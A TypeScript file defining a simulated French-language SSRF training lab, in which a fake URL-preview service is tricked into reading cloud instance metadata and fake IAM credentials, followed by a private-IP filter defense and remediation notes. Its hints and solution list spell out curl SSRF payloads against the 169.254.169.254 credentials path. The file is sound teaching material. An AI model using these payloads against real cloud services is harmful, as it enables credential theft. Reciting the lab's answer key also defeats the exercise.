import type { Effect, HttpRequest, HttpResponse, LabDefinition, Page, TargetState } from "../engine/types";

const HOST = "preview.hackinx.lab";
const META_IP = "169.254.169.254";

/** Ressources internes « atteignables » par le serveur (et non par le client). */
const INTERNAL: Record<string, { body: string; flag?: string; loot?: { id: string; title: string; text: string } }> = {
  [`http://${META_IP}/latest/meta-data/`]: {
    body: ["ami-id", "hostname", "iam/", "instance-id", "local-ipv4", "public-ipv4"].join("\n"),
    flag: "ssrf:metadata",
  },
  [`http://${META_IP}/latest/meta-data/iam/security-credentials/`]: { body: "webapp-prod-role" },
  [`http://${META_IP}/latest/meta-data/iam/security-credentials/webapp-prod-role`]: {
    body: JSON.stringify(
      {
        Code: "Success",
        Type: "AWS-HMAC",
        AccessKeyId: "ASIA4EXAMPLE7FAKE",
        SecretAccessKey: "wJalrFAKE/K7MDENG/bPxRfiCYEXAMPLEKEY",
        Token: "FQoGZXIvYXdzEJr//////////wEaD…(simulé)",
        Expiration: "2030-01-01T00:00:00Z",
      },
      null,
      2,
    ),
    flag: "ssrf:creds",
    loot: { id: "aws-creds", title: "Identifiants IAM temporaires (simulés)", text: "AccessKeyId: ASIA4EXAMPLE7FAKE\nSecretAccessKey: wJalrFAKE/K7MDENG/bPxRfiCYEXAMPLEKEY\nRole: webapp-prod-role" },
  },
  "http://localhost/admin": { body: "Panneau d'administration interne (accès réservé 127.0.0.1)", flag: "ssrf:localhost" },
};

function isPrivate(host: string): boolean {
  return (
    host === META_IP ||
    host === "localhost" ||
    host === "127.0.0.1" ||
    /^10\./.test(host) ||
    /^192\.168\./.test(host) ||
    /^172\.(1[6-9]|2\d|3[01])\./.test(host)
  );
}

function appPage(result?: { url: string; body: string; status: number }): Page {
  return {
    title: "URL Preview — service interne",
    theme: "cloud",
    brand: "CloudSnap — aperçu d'URL",
    blocks: [
      { type: "hero", title: "Aperçu d'URL", subtitle: "Le serveur récupère l'URL fournie et affiche son contenu." },
      {
        type: "form",
        action: "/fetch",
        method: "GET",
        fields: [{ name: "url", label: "URL à prévisualiser", placeholder: "https://exemple.com/image.png", value: result?.url }],
        submit: "Prévisualiser",
        note: "GET /fetch?url=…",
      },
      ...(result
        ? [
            { type: "heading", text: `Réponse (${result.status})` } as const,
            { type: "code", text: result.body, title: result.url } as const,
          ]
        : []),
    ],
  };
}

function server(req: HttpRequest, state: TargetState): HttpResponse {
  if (req.path !== "/fetch") return { status: 200, page: appPage(), showInBrowser: true };

  const target = req.query.url ?? "";
  const u = /^https?:\/\//.test(target) ? target : `http://${target}`;
  let host = "";
  try {
    host = new URL(u).hostname;
  } catch {
    return { status: 400, page: appPage({ url: target, body: "URL invalide", status: 400 }), showInBrowser: true };
  }

  // Défense : liste blanche / blocage des adresses internes.
  if (state.defenses.includes("ssrf-filter") && isPrivate(host)) {
    return {
      status: 403,
      page: appPage({ url: u, body: "Bloqué : adresse interne non autorisée (liste blanche de domaines)", status: 403 }),
      showInBrowser: true,
      effects: [{ type: "flag", id: "defended" }],
    };
  }

  // Ressource interne atteinte via SSRF.
  const normalized = u.replace(/\/$/, "") + (u.endsWith("/") ? "/" : "");
  const hit = INTERNAL[u] ?? INTERNAL[normalized] ?? INTERNAL[u + "/"];
  if (hit) {
    const effects: Effect[] = [{ type: "flag", id: "ssrf:internal" }];
    if (hit.flag) effects.push({ type: "flag", id: hit.flag });
    if (hit.loot) effects.push({ type: "loot", item: { id: hit.loot.id, title: hit.loot.title, kind: "secret", text: hit.loot.text } });
    return { status: 200, page: appPage({ url: u, body: hit.body, status: 200 }), showInBrowser: true, effects };
  }

  if (isPrivate(host)) {
    return { status: 502, page: appPage({ url: u, body: "Connexion refusée (rien n'écoute sur ce chemin interne)", status: 502 }), showInBrowser: true };
  }

  // URL externe « normale » : aperçu générique.
  return {
    status: 200,
    page: appPage({ url: u, body: `<!doctype html>\n<title>${host}</title>\n<h1>Page de ${host}</h1>`, status: 200 }),
    showInBrowser: true,
    effects: [{ type: "flag", id: "ssrf:external" }],
  };
}

export const ssrfLab: LabDefinition = {
  slug: "ssrf",
  title: "Server-Side Request Forgery (SSRF)",
  category: "Web",
  difficulty: "Intermédiaire",
  duration: 20,
  summary: "Détournez un service d'aperçu d'URL pour forcer le serveur à lire les métadonnées cloud internes et exfiltrer des identifiants — puis filtrez les adresses privées.",
  tags: ["SSRF", "OWASP A10", "cloud", "métadonnées"],
  owasp: "A10:2021",
  cwe: "CWE-918",
  briefing: {
    context: "CloudSnap propose un aperçu d'URL : vous donnez une URL, le serveur la récupère et affiche son contenu. Le serveur tourne sur une instance cloud.",
    mission: "Faire pointer l'aperçu vers des ressources internes (169.254.169.254) pour lire les métadonnées, puis les identifiants IAM. Activez ensuite le filtrage.",
    target: `http://${HOST}/`,
    tools: ["curl", "open", "defense"],
  },
  startUrl: `http://${HOST}/`,
  webHosts: [HOST],
  panels: ["browser", "serverlog"],
  commands: ["curl", "open"],
  serverLogTitle: "access.log",
  server,
  files: {
    "notes.txt": [
      "Service d'aperçu : GET /fetch?url=<URL>",
      "Sur AWS, les métadonnées d'instance sont servies à :",
      `  http://${META_IP}/latest/meta-data/`,
      "Les identifiants temporaires du rôle se trouvent sous :",
      "  .../iam/security-credentials/<nom-du-role>",
    ].join("\n"),
  },
  steps: [
    { flag: "ssrf:external", title: "Prévisualiser une URL externe", detail: "Comprendre le fonctionnement normal.", hint: `curl "http://${HOST}/fetch?url=https://exemple.com"` },
    { flag: "ssrf:metadata", title: "Atteindre les métadonnées internes", detail: "Faire lire 169.254.169.254 au serveur.", hint: `url=http://${META_IP}/latest/meta-data/`, command: `curl "http://${HOST}/fetch?url=http://${META_IP}/latest/meta-data/"` },
    { flag: "ssrf:creds", title: "Exfiltrer les identifiants IAM", detail: "Suivre le chemin iam/security-credentials/.", hint: `url=http://${META_IP}/latest/meta-data/iam/security-credentials/webapp-prod-role`, command: `curl "http://${HOST}/fetch?url=http://${META_IP}/latest/meta-data/iam/security-credentials/webapp-prod-role"` },
    { flag: "defended", title: "Filtrer les adresses internes", detail: "Bloquer les IP privées / métadonnées.", hint: "defense on ssrf-filter, puis réessayez la métadonnée → 403.", defense: true },
  ],
  defenses: [
    {
      id: "ssrf-filter",
      title: "Liste blanche + blocage des IP internes",
      description: "N'autoriser que des domaines approuvés, résoudre l'hôte et refuser toute IP privée, loopback ou 169.254.169.254.",
      snippet: {
        lang: "js",
        code: `const ip = await dns.lookup(new URL(url).hostname);
if (isPrivate(ip) || ip === "169.254.169.254") {
  throw new Error("Cible interne interdite");
}
// + liste blanche de domaines et désactivation des redirections`,
      },
    },
  ],
  explanation: {
    how: [
      "Le serveur récupère une URL fournie par l'utilisateur sans la valider.",
      "On lui fait viser des ressources internes inaccessibles depuis l'extérieur (169.254.169.254).",
      "Le service de métadonnées cloud expose alors des identifiants temporaires.",
    ],
    impact: [
      "Vol d'identifiants IAM → accès à l'infrastructure cloud.",
      "Accès à des services internes (bases, panneaux d'admin) normalement cloisonnés.",
    ],
    remediation: [
      "Liste blanche stricte des domaines autorisés.",
      "Résoudre et refuser les IP privées / loopback / lien-local.",
      "Désactiver les redirections, exiger IMDSv2 (jetons) côté cloud.",
    ],
    references: [
      { label: "OWASP — SSRF", url: "https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_%28SSRF%29/" },
      { label: "CWE-918 — SSRF", url: "https://cwe.mitre.org/data/definitions/918.html" },
    ],
  },
  motd: [`HACKINX — lab « SSRF ». Service d'aperçu d'URL sur ${HOST}.`, "Astuce : « cat notes.txt » rappelle le chemin des métadonnées cloud."],
  quiz: "web",
  solution: [
    `curl "http://${HOST}/fetch?url=https://exemple.com"`,
    `curl "http://${HOST}/fetch?url=http://${META_IP}/latest/meta-data/"`,
    `curl "http://${HOST}/fetch?url=http://${META_IP}/latest/meta-data/iam/security-credentials/webapp-prod-role"`,
    "defense on ssrf-filter",
    `curl "http://${HOST}/fetch?url=http://${META_IP}/latest/meta-data/"`,
  ],
};
